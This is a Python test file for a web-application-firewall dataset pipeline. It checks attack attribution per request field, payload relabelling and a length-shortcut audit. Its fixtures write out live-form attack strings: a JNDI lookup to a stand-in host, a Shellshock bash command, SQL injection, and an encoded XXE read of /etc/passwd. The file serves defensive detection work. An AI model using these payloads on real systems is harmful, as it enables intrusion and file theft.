"""Tests for v1.2 ML data purification: field-level attack attribution, cross-label refinement,
boilerplate UA/Referer exclusion, and length-shortcut audit.
"""

from wafi_datasets.core.taxonomy import refine_field_langs, value_has_strong_attack_construct
from wafi_datasets.pipeline.ml_export import _compute_length_auc


def test_field_level_attribution_rejects_boilerplate_ua_and_referer():
    # Plain browser User-Agent & normal Referer inside an attack request MUST NOT be labeled attack!
    assert (
        value_has_strong_attack_construct(
            "Mozilla/5.0 (Windows NT 6.1; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/74.0.372",
            surface="header",
            param_key="user-agent",
        )
        is False
    )
    assert (
        value_has_strong_attack_construct(
            "https://portal.finance-analytics.co/reports",
            surface="header",
            param_key="referer",
        )
        is False
    )
    assert (
        value_has_strong_attack_construct(
            "g.a000yQhGY0VoMOyczkohxP5V-BmARmxOUk2ao5VK_euJnz5pyAvT7ev3PyRZ",
            surface="cookie",
            param_key="SID",
        )
        is False
    )

    # Real attacks in UA / Referer / Cookie / Query MUST be attributed as attack!
    assert (
        value_has_strong_attack_construct(
            "${jndi:ldap://evil.invalid/a}",
            surface="header",
            param_key="user-agent",
        )
        is True
    )
    assert (
        value_has_strong_attack_construct(
            "() { :; }; /bin/bash -c 'id'",
            surface="header",
            param_key="user-agent",
        )
        is True
    )
    assert (
        value_has_strong_attack_construct(
            "1'%20UNION%20SELECT%201,version()--",
            surface="query",
            param_key="id",
        )
        is True
    )


def test_refine_field_langs_fixes_xxe_mislabeled_as_ssrf():
    xxe = '%3ckgl%20xmlns%3axi%3d%22http%3a%2f%2fwww.w3.org%2f2001%2fXInclude%22%3e%3cxi%3ainclude%20href%3d%22file:///etc/passwd%22/%3e'
    assert refine_field_langs(xxe, ["ssrf"]) == ["xml"]
    assert refine_field_langs("${jndi:ldap://x.invalid/a}", ["shell"]) == ["lookup"]
    assert refine_field_langs("1' OR 1=1--", ["sql"]) == ["sql"]


def test_length_shortcut_auc_detects_skew_and_rewards_balance():
    skewed = [{"label": 1, "value": "x" * 30} for _ in range(50)] + [
        {"label": 0, "value": "y" * 500} for _ in range(50)
    ]
    assert _compute_length_auc(skewed) == 1.0

    balanced = [{"label": 1, "value": "x" * (50 + i)} for i in range(50)] + [
        {"label": 0, "value": "y" * (50 + i)} for i in range(50)
    ]
    assert _compute_length_auc(balanced) == 0.5
